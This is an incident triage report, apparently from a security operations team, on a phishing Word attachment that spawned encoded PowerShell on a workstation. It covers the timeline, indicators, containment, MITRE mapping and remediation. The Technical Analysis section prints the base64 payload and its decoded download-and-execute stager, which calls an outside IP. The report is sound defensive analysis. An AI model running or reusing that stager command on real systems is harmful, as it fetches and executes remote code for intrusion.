# Incident Triage Report — Endpoint Threat Investigation

**Report ID:** IR-2024-0042  
**Analyst:** Security Analyst  
**Date/Time:** 2024-01-15 14:32 UTC  
**Host:** WORKSTATION-07 (192.168.1.42)  
**User:** jsmith (Domain: CORP)  
**Severity:** High  
**Status:** Contained  

---

## Executive Summary

A Splunk alert fired at 14:18 UTC indicating PowerShell encoded command execution on WORKSTATION-07. Investigation confirmed that PowerShell was launched by Microsoft Word with a base64-encoded payload. The decoded command attempted to download a second-stage script from an external IP. The host was isolated at 14:28 UTC. No lateral movement was detected.

---

## Alert Details

| Field | Value |
|-------|-------|
| Alert Name | RULE 3: Suspicious Child Process from Office App |
| MITRE Technique | T1566.001 / T1059.001 |
| Triggering Event | Sysmon Event ID 1 |
| Parent Process | `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE` |
| Child Process | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| CommandLine | `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand <base64>` |

---

## Timeline of Events

| Time (UTC) | Event | Source |
|------------|-------|--------|
| 14:11 | jsmith opened email attachment `Invoice_Q4_2024.docx` | Mail logs |
| 14:12 | WINWORD.EXE opened `Invoice_Q4_2024.docx` | Sysmon EID 1 |
| 14:12 | Word process spawned `powershell.exe` with encoded command | Sysmon EID 1 |
| 14:12 | PowerShell made outbound connection to 45.33.32.156:443 | Sysmon EID 3 |
| 14:13 | PowerShell wrote file `C:\Users\jsmith\AppData\Roaming\svc.ps1` | Sysmon EID 11 |
| 14:14 | Second PowerShell instance launched from `svc.ps1` | Sysmon EID 1 |
| 14:18 | Splunk alert fired: PowerShell encoded command + Office parent | Splunk Alert |
| 14:22 | Analyst began investigation | — |
| 14:28 | Host isolated from network (VLAN change) | Network team |
| 14:30 | Alert escalated to Incident Response | — |
| 14:32 | Report created | — |

---

## Technical Analysis

### Decoded PowerShell Payload

**Base64 Encoded (from Sysmon CommandLine):**
```
cABvAHcAZQByAHMAaABlAGwAbAAgAC0AbgBvAHAAIAAtAGMAIAAiAEkARQBYACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwAHMAOgAvAC8ANAA1AC4AMwAzAC4AMwAyAC4AMQA1ADYALwBzAHQAYQBnAGUAMgAnACkAIgA=
```

**Decoded (UTF-16LE):**
```powershell
powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString('https://45.33.32.156/stage2')"
```

**Assessment:** Classic "stager" payload. Downloads and executes a second-stage script in memory without writing to disk (fileless technique). IEX (Invoke-Expression) is a well-known indicator of malicious PS activity.

### Network Indicator

| IOC | Type | Details |
|-----|------|---------|
| 45.33.32.156 | IP Address | External C2 — VirusTotal: 12/87 detections |
| 45.33.32.156/stage2 | URL | Stage 2 payload endpoint |

### File Indicators

| File | Hash (SHA256) | Location |
|------|---------------|----------|
| Invoice_Q4_2024.docx | `a3f5bc8d9e1c7...` | `C:\Users\jsmith\Downloads\` |
| svc.ps1 | `b8e2cd4f1a9d0...` | `C:\Users\jsmith\AppData\Roaming\` |

### Registry Changes

No persistence registry keys observed during the investigation window. The attack may have been caught before the persistence stage executed.

---

## Containment Actions Taken

- [x] Host WORKSTATION-07 isolated via VLAN change (14:28 UTC)
- [x] jsmith's AD account suspended pending investigation
- [x] C2 IP 45.33.32.156 blocked at perimeter firewall
- [x] Email attachment `Invoice_Q4_2024.docx` quarantined at email gateway
- [x] Hash of document pushed to EDR block list

---

## MITRE ATT&CK Mapping

| Tactic | Technique | Sub-Technique | Evidence |
|--------|-----------|---------------|----------|
| Initial Access | T1566 - Phishing | T1566.001 - Spearphishing Attachment | Malicious Word doc via email |
| Execution | T1059 - Command and Scripting Interpreter | T1059.001 - PowerShell | Encoded PS from Word macro |
| Defense Evasion | T1140 - Deobfuscate/Decode Files | — | Base64 encoded payload |
| Command & Control | T1071 - Application Layer Protocol | T1071.001 - Web Protocols | HTTPS to 45.33.32.156 |

---

## Remediation Recommendations

1. **Re-image WORKSTATION-07** — Host should be considered fully compromised.
2. **Reset jsmith credentials** — Active Directory password + all application accounts.
3. **Block macros organization-wide** — Restrict to signed macros only via Group Policy.
4. **Enable PowerShell logging** — Script Block Logging (Event 4104) and Transcription.
5. **Deploy AppLocker** — Restrict PowerShell execution for non-admin users.
6. **User awareness training** — Phishing simulation and reporting awareness for jsmith's team.

---

## Lessons Learned

- Detection fired within 6 minutes of initial execution — response time acceptable.
- Sysmon telemetry was critical: without it, the encoded command would not have been visible.
- Alert correlation between RULE 2 (PS encoded) and RULE 3 (Office child process) gave high confidence, reducing false positive risk.
- Consider adding YARA scanning for macro-enabled Office documents at the email gateway.

---

*Report generated by: Security Analyst | Reviewed by: SOC Lead*
